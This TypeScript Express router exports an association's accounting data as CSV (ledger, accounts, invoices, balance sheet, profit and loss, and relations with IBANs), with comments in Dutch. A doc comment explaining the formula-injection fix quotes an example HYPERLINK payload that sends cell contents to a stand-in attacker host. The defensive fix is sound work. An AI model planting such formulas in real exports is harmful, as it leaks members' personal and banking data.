/** Exporteren naar CSV. */

import { Router, Response } from 'express';
import db from '../../database/connection';
import { authenticateToken, requireRole, AuthRequest } from '../../middleware/auth';
import { asyncHandler, ApiError } from '../../middleware/errorHandler';
import { csvBestand } from '../../utils/csv';
import { uitCenten, uitCentenOfLeeg } from '../../utils/centen';

const router = Router();

// =====================================================
// EXPORT ENDPOINTS
// =====================================================

/**
 * Zet gegevens om naar CSV voor de zes boekhoudexports.
 *
 * De eigen veldopbouw die hier stond quootte netjes volgens RFC 4180, maar
 * liet formule-injectie staan: een relatienaam of omschrijving die met `=`,
 * `+`, `-` of `@` begint wordt door Excel, LibreOffice en Google Sheets
 * uitgevoerd zodra de penningmeester het bestand opent. Een relatie die
 * `=HYPERLINK("http://kwaad/"&A1,"klik")` heet stuurt dan de inhoud van de
 * export - inclusief IBAN's uit de relatielijst - naar een adres van de
 * aanvaller, en de penningmeester ziet alleen een link. Aanhalingstekens
 * helpen daar niet tegen: die zijn CSV-syntaxis en worden bij het inlezen
 * weggehaald voordat de cel geëvalueerd wordt.
 *
 * Puntkomma als scheidingsteken en de komma als decimaalteken blijven zoals
 * ze waren: dat is wat Excel in deze regio verwacht, en elke afwijking breekt
 * de import bij iedereen die deze exports al gebruikt. csvVeld doet allebei
 * zodra het scheidingsteken `;` is.
 *
 * De kopregel gaat door dezelfde weg als de gegevens. Die teksten staan vast
 * in de code en kunnen dus nooit gevaarlijk zijn, maar een uitzondering
 * ervoor levert alleen een tweede pad op dat apart moet blijven kloppen - en
 * geen enkele kop begint met een van die tekens, dus er verandert niets aan
 * de uitvoer.
 */
function toCSV(data: any[], columns: { key: string; header: string }[]): string {
  return csvBestand(
    columns.map((c) => c.header),
    data.map((row) => columns.map((c) => row[c.key])),
    ';',
  );
}

// Export transactions (grootboek)
router.get(
  '/export/transactions',
  authenticateToken,
  requireRole('admin', 'board'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { fiscalYearId, format = 'csv' } = req.query;

    let query = `
        SELECT
            t.transaction_number,
            t.transaction_date,
            t.transaction_type,
            t.reference,
            t.description AS transaction_description,
            tl.description AS line_description,
            a.code AS account_code,
            a.name AS account_name,
            tl.debit_amount_cents / 100.0 AS debit_amount,
            tl.credit_amount_cents / 100.0 AS credit_amount,
            cc.name AS cost_center
        FROM transactions t
        JOIN transaction_lines tl ON t.id = tl.transaction_id
        JOIN accounts a ON tl.account_id = a.id
        LEFT JOIN cost_centers cc ON tl.cost_center_id = cc.id
        WHERE t.association_id = ?
    `;
    const params: unknown[] = [associationId];

    if (fiscalYearId) {
      query += ' AND t.fiscal_year_id = ?';
      params.push(fiscalYearId);
    }

    query += ' ORDER BY t.transaction_date, t.transaction_number, a.code';

    const transactions = db.prepare(query).all(...params);

    if (format === 'csv') {
      const csv = toCSV(transactions, [
        { key: 'transaction_number', header: 'Boekstuknummer' },
        { key: 'transaction_date', header: 'Datum' },
        { key: 'transaction_type', header: 'Type' },
        { key: 'reference', header: 'Referentie' },
        { key: 'transaction_description', header: 'Omschrijving' },
        { key: 'account_code', header: 'Rekeningcode' },
        { key: 'account_name', header: 'Rekeningnaam' },
        { key: 'line_description', header: 'Regelomschrijving' },
        { key: 'debit_amount', header: 'Debet' },
        { key: 'credit_amount', header: 'Credit' },
        { key: 'cost_center', header: 'Kostenplaats' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="grootboek_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv); // BOM for Excel
    } else {
      res.json(transactions);
    }
  }),
);

// Export chart of accounts (rekeningschema)
router.get(
  '/export/accounts',
  authenticateToken,
  requireRole('admin', 'board'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { fiscalYearId, format = 'csv' } = req.query;

    let balanceQuery = '';
    // Leeg, niet [associationId]: de vereniging van de buitenste WHERE wordt
    // hieronder bij .all() al apart meegegeven, achter de parameters van de
    // LEFT JOIN aan. Stond hij hier ook, dan kreeg de query steevast een
    // parameter te veel - een zonder boekjaar en twee met - en liep elke
    // aanroep van deze export stuk. Niet soms: altijd, in beide takken. Dat
    // bleef staan omdat geen enkele test deze route ooit aanriep.
    const params: unknown[] = [];

    if (fiscalYearId) {
      balanceQuery = `
            LEFT JOIN (
                SELECT tl.account_id,
                       SUM(tl.debit_amount_cents) AS total_debit,
                       SUM(tl.credit_amount_cents) AS total_credit
                FROM transaction_lines tl
                JOIN transactions t ON tl.transaction_id = t.id
                WHERE t.association_id = ? AND t.fiscal_year_id = ?
                GROUP BY tl.account_id
            ) bal ON a.id = bal.account_id
        `;
      params.push(associationId, fiscalYearId);
    }

    const accounts = db
      .prepare(
        `
        SELECT
            a.code,
            a.name,
            a.account_type,
            a.account_subtype,
            a.description,
            a.opening_balance_cents,
            ${fiscalYearId ? 'COALESCE(bal.total_debit, 0) AS total_debit, COALESCE(bal.total_credit, 0) AS total_credit' : '0 AS total_debit, 0 AS total_credit'}
        FROM accounts a
        ${balanceQuery}
        WHERE a.association_id = ?
        ORDER BY a.code
    `,
      )
      .all(...params, associationId);

    const accountsWithBalance = accounts.map((a) => ({
      code: a.code,
      name: a.name,
      account_type: a.account_type,
      account_subtype: a.account_subtype,
      description: a.description,
      opening_balance: uitCentenOfLeeg(a.opening_balance_cents),
      total_debit: uitCenten(a.total_debit),
      total_credit: uitCenten(a.total_credit),
      current_balance: uitCenten((a.opening_balance_cents || 0) + a.total_debit - a.total_credit),
    }));

    if (format === 'csv') {
      const csv = toCSV(accountsWithBalance, [
        { key: 'code', header: 'Code' },
        { key: 'name', header: 'Naam' },
        { key: 'account_type', header: 'Type' },
        { key: 'account_subtype', header: 'Subtype' },
        { key: 'description', header: 'Omschrijving' },
        { key: 'opening_balance', header: 'Beginsaldo' },
        { key: 'total_debit', header: 'Totaal Debet' },
        { key: 'total_credit', header: 'Totaal Credit' },
        { key: 'current_balance', header: 'Huidig Saldo' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="rekeningschema_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv);
    } else {
      res.json(accountsWithBalance);
    }
  }),
);

// Export invoices (facturen)
router.get(
  '/export/invoices',
  authenticateToken,
  requireRole('admin', 'board'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { fiscalYearId, format = 'csv' } = req.query;

    let query = `
        SELECT
            i.invoice_number,
            i.invoice_type,
            i.invoice_date,
            i.due_date,
            i.status,
            r.name AS relation_name,
            r.relation_number,
            i.reference,
            i.description,
            i.subtotal_cents / 100.0 AS subtotal,
            i.vat_amount_cents / 100.0 AS vat_amount,
            i.total_cents / 100.0 AS total,
            i.amount_paid_cents / 100.0 AS amount_paid
        FROM invoices i
        LEFT JOIN accounting_relations r ON i.relation_id = r.id
        WHERE i.association_id = ?
    `;
    const params: unknown[] = [associationId];

    if (fiscalYearId) {
      query += ' AND i.fiscal_year_id = ?';
      params.push(fiscalYearId);
    }

    query += ' ORDER BY i.invoice_date DESC, i.invoice_number';

    const invoices = db.prepare(query).all(...params);

    if (format === 'csv') {
      const csv = toCSV(invoices, [
        { key: 'invoice_number', header: 'Factuurnummer' },
        { key: 'invoice_type', header: 'Type' },
        { key: 'invoice_date', header: 'Factuurdatum' },
        { key: 'due_date', header: 'Vervaldatum' },
        { key: 'status', header: 'Status' },
        { key: 'relation_name', header: 'Relatie' },
        { key: 'relation_number', header: 'Relatienummer' },
        { key: 'reference', header: 'Referentie' },
        { key: 'description', header: 'Omschrijving' },
        { key: 'subtotal', header: 'Subtotaal' },
        { key: 'vat_amount', header: 'BTW' },
        { key: 'total', header: 'Totaal' },
        { key: 'amount_paid', header: 'Betaald' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="facturen_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv);
    } else {
      res.json(invoices);
    }
  }),
);

// Export balance sheet (balans)
router.get(
  '/export/balance-sheet',
  authenticateToken,
  requireRole('admin', 'board'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { fiscalYearId, format = 'csv' } = req.query;

    if (!fiscalYearId) {
      throw new ApiError(400, 'Boekjaar is verplicht.');
    }

    const accounts = db
      .prepare(
        `
        -- Het boekjaar hoort bij het optellen zelf en niet in de ON-clausule
        -- van een LEFT JOIN: daar maakt het t.* leeg maar blijft
        -- tl.debit_amount_cents gewoon meetellen. Zo stond in deze export alles wat
        -- er ooit geboekt is, uit elk boekjaar. Meteen ook de vereniging en de
        -- vlag is_posted erbij: een concept hoort niet in een rapport.
        SELECT
            a.code,
            a.name,
            a.account_type,
            a.account_subtype,
            a.opening_balance_cents,
            COALESCE(bal.total_debit, 0) AS total_debit,
            COALESCE(bal.total_credit, 0) AS total_credit
        FROM accounts a
        LEFT JOIN (
            SELECT tl.account_id,
                SUM(tl.debit_amount_cents) AS total_debit,
                SUM(tl.credit_amount_cents) AS total_credit
            FROM transaction_lines tl
            JOIN transactions t ON tl.transaction_id = t.id
            WHERE t.association_id = ? AND t.is_posted = 1 AND t.fiscal_year_id = ?
            GROUP BY tl.account_id
        ) bal ON bal.account_id = a.id
        WHERE a.association_id = ?
          AND a.account_type IN ('asset', 'liability', 'equity')
        ORDER BY a.code
    `,
      )
      .all(associationId, fiscalYearId, associationId);

    const balanceSheet = accounts.map((a) => {
      const balance = (a.opening_balance_cents || 0) + a.total_debit - a.total_credit;
      return {
        code: a.code,
        name: a.name,
        account_type: a.account_type,
        account_subtype: a.account_subtype,
        opening_balance: uitCenten(a.opening_balance_cents || 0),
        total_debit: uitCenten(a.total_debit),
        total_credit: uitCenten(a.total_credit),
        current_balance: uitCenten(balance),
      };
    });

    if (format === 'csv') {
      const csv = toCSV(balanceSheet, [
        { key: 'code', header: 'Code' },
        { key: 'name', header: 'Naam' },
        { key: 'account_type', header: 'Type' },
        { key: 'account_subtype', header: 'Subtype' },
        { key: 'opening_balance', header: 'Beginsaldo' },
        { key: 'total_debit', header: 'Totaal Debet' },
        { key: 'total_credit', header: 'Totaal Credit' },
        { key: 'current_balance', header: 'Eindsaldo' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="balans_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv);
    } else {
      res.json(balanceSheet);
    }
  }),
);

// Export profit & loss (winst & verlies)
router.get(
  '/export/profit-loss',
  authenticateToken,
  requireRole('admin', 'board'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { fiscalYearId, format = 'csv' } = req.query;

    if (!fiscalYearId) {
      throw new ApiError(400, 'Boekjaar is verplicht.');
    }

    const accounts = db
      .prepare(
        `
        -- Het boekjaar hoort bij het optellen zelf en niet in de ON-clausule
        -- van een LEFT JOIN: daar maakt het t.* leeg maar blijft
        -- tl.debit_amount_cents gewoon meetellen. Zo stond in deze export alles wat
        -- er ooit geboekt is, uit elk boekjaar. Meteen ook de vereniging en de
        -- vlag is_posted erbij: een concept hoort niet in een rapport.
        SELECT
            a.code,
            a.name,
            a.account_type,
            a.account_subtype,
            COALESCE(bal.total_debit, 0) AS total_debit,
            COALESCE(bal.total_credit, 0) AS total_credit
        FROM accounts a
        LEFT JOIN (
            SELECT tl.account_id,
                SUM(tl.debit_amount_cents) AS total_debit,
                SUM(tl.credit_amount_cents) AS total_credit
            FROM transaction_lines tl
            JOIN transactions t ON tl.transaction_id = t.id
            WHERE t.association_id = ? AND t.is_posted = 1 AND t.fiscal_year_id = ?
            GROUP BY tl.account_id
        ) bal ON bal.account_id = a.id
        WHERE a.association_id = ?
          AND a.account_type IN ('income', 'expense')
        ORDER BY a.account_type DESC, a.code
    `,
      )
      .all(associationId, fiscalYearId, associationId);

    let inkomsten = 0;
    let uitgaven = 0;
    const profitLoss = accounts.map((a) => {
      const isInkomst = a.account_type === 'income';
      const amount = isInkomst ? a.total_credit - a.total_debit : a.total_debit - a.total_credit;
      if (isInkomst) inkomsten += amount;
      else uitgaven += amount;
      return {
        code: a.code,
        name: a.name,
        account_type: a.account_type,
        account_subtype: a.account_subtype,
        total_debit: uitCenten(a.total_debit),
        total_credit: uitCenten(a.total_credit),
        amount: uitCenten(amount),
      };
    });

    const totalIncome = uitCenten(inkomsten);
    const totalExpenses = uitCenten(uitgaven);
    const netResult = uitCenten(inkomsten - uitgaven);

    if (format === 'csv') {
      const dataWithTotals = [
        ...profitLoss,
        {
          code: '',
          name: '--- TOTALEN ---',
          account_type: '',
          account_subtype: '',
          total_debit: 0,
          total_credit: 0,
          amount: 0,
        },
        {
          code: '',
          name: 'Totaal inkomsten',
          account_type: 'income',
          account_subtype: '',
          total_debit: 0,
          total_credit: 0,
          amount: totalIncome,
        },
        {
          code: '',
          name: 'Totaal uitgaven',
          account_type: 'expense',
          account_subtype: '',
          total_debit: 0,
          total_credit: 0,
          amount: totalExpenses,
        },
        {
          code: '',
          name: 'Netto resultaat',
          account_type: 'result',
          account_subtype: '',
          total_debit: 0,
          total_credit: 0,
          amount: netResult,
        },
      ];

      const csv = toCSV(dataWithTotals, [
        { key: 'code', header: 'Code' },
        { key: 'name', header: 'Naam' },
        { key: 'account_type', header: 'Type' },
        { key: 'account_subtype', header: 'Subtype' },
        { key: 'total_debit', header: 'Totaal Debet' },
        { key: 'total_credit', header: 'Totaal Credit' },
        { key: 'amount', header: 'Bedrag' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="winst_verlies_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv);
    } else {
      res.json({ accounts: profitLoss, totals: { totalIncome, totalExpenses, netResult } });
    }
  }),
);

// Export relations (debiteuren/crediteuren)
//
// Deze export bevat IBAN, e-mailadres en woonadres van leden en leveranciers.
// GET /relations laat daar alleen de beheerder bij; dan hoort dezelfde lijst
// als bestand niet ruimer te staan.
router.get(
  '/export/relations',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const associationId = req.user!.associationId;
    const { format = 'csv' } = req.query;

    const relations = db
      .prepare(
        `
        SELECT
            relation_number,
            name,
            relation_type,
            email,
            phone,
            address_line AS address,
            postal_code,
            city,
            country,
            vat_number,
            iban,
            payment_term_days,
            credit_limit_cents / 100.0 AS credit_limit,
            balance_cents / 100.0 AS balance
        FROM accounting_relations
        WHERE association_id = ?
        ORDER BY relation_type, name
    `,
      )
      .all(associationId);

    if (format === 'csv') {
      const csv = toCSV(relations, [
        { key: 'relation_number', header: 'Relatienummer' },
        { key: 'name', header: 'Naam' },
        { key: 'relation_type', header: 'Type' },
        { key: 'email', header: 'E-mail' },
        { key: 'phone', header: 'Telefoon' },
        { key: 'address', header: 'Adres' },
        { key: 'postal_code', header: 'Postcode' },
        { key: 'city', header: 'Plaats' },
        { key: 'country', header: 'Land' },
        { key: 'vat_number', header: 'BTW-nummer' },
        { key: 'iban', header: 'IBAN' },
        { key: 'payment_term_days', header: 'Betalingstermijn' },
        { key: 'credit_limit', header: 'Kredietlimiet' },
        { key: 'balance', header: 'Saldo' },
      ]);

      res.setHeader('Content-Type', 'text/csv; charset=utf-8');
      // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
      // geen gebruikersinvoer die de kopregel kan verminken.
      res.setHeader(
        'Content-Disposition',
        `attachment; filename="relaties_${new Date().toISOString().split('T')[0]}.csv"`,
      );
      res.send('﻿' + csv);
    } else {
      res.json(relations);
    }
  }),
);

export default router;
